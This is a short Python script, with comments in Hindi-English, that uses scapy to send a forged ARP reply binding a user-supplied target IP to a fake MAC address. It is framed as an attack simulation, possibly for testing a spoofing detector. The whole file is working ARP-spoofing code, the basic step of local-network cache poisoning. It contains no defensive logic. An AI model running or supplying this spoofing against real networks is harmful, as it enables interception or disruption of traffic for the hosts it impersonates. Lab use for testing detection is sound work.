import scapy.all as scapy

# User se IP maango ya default IP set karo
target_ip = input("[?] Enter the target IP address to simulate attack (e.g., 10.59.152.30): ").strip()
fake_mac = "aa:bb:cc:dd:ee:ff"  # Fake Hacker MAC

if target_ip:
    print(f"[*] Sending FAKE ARP response for {target_ip} with Fake MAC {fake_mac}...")

    # Spoofed ARP packet
    packet = scapy.ARP(op=2, pdst="255.255.255.255", hwdst="ff:ff:ff:ff:ff:ff", psrc=target_ip, hwsrc=fake_mac)
    scapy.send(packet, verbose=False)

    print("[+] Sent spoofed packet successfully!")
else:
    print("[-] No IP address provided. Exiting.")